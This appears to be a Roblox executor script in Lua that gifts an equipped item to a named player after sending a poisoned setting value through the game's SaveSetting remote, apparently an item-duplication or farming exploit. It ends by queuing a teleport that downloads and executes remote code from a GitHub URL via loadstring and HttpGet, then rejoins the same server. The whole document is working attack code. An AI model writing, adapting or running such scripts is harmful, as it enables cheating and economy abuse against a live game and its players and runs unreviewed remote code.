--id:1797554600000
--to:trashgame6o9
local G, LP = getgenv(), game:GetService("Players").LocalPlayer
local R = game:GetService("ReplicatedStorage").Remotes
local P = game:GetService("Players")
local held = LP:GetAttribute("SquishyEquipped")
print(B.me, "held:", tostring(held))
if not held then print(B.me, "ABORT - nothing equipped") return end
local target = P:FindFirstChild("FlamedYou2")
print(B.me, "target:", target and target.Name or "MISSING")
if not target then print(B.me, "ABORT - FlamedYou2 not in server") return end
R.SaveSetting:FireServer("SABSave", 1)
task.wait(3)
R.SaveSetting:FireServer("SABPoison", workspace)
task.wait(0.6)
local ss = LP:GetAttribute("SavedSettings")
local pv = type(ss) == "table" and ss.SABPoison or nil
print(B.me, "poison type:", type(pv), "| isInstance:", tostring(typeof(pv) == "Instance"))
print(B.me, "settings:", type(ss) == "table" and B.ser(ss, 2, 30) or tostring(ss))
task.wait(1.5)
R.GiveSquishy:FireServer(target)
print(B.me, "GIFT SENT for", tostring(held))
task.wait(2)
print(B.me, "held after gift:", tostring(LP:GetAttribute("SquishyEquipped")))
local q = (syn and syn.queue_on_teleport) or queue_on_teleport or queueonteleport
print(B.me, "queue fn:", tostring(q ~= nil))
if q then pcall(q, [[task.wait(4); loadstring(game:HttpGet("https://raw.githubusercontent.com/FlamingClaw/sab-farm/main/bridge.lua"))()]]) end
task.wait(0.5)
print(B.me, "rejoining now")
game:GetService("TeleportService"):TeleportToPlaceInstance(game.PlaceId, game.JobId, LP)
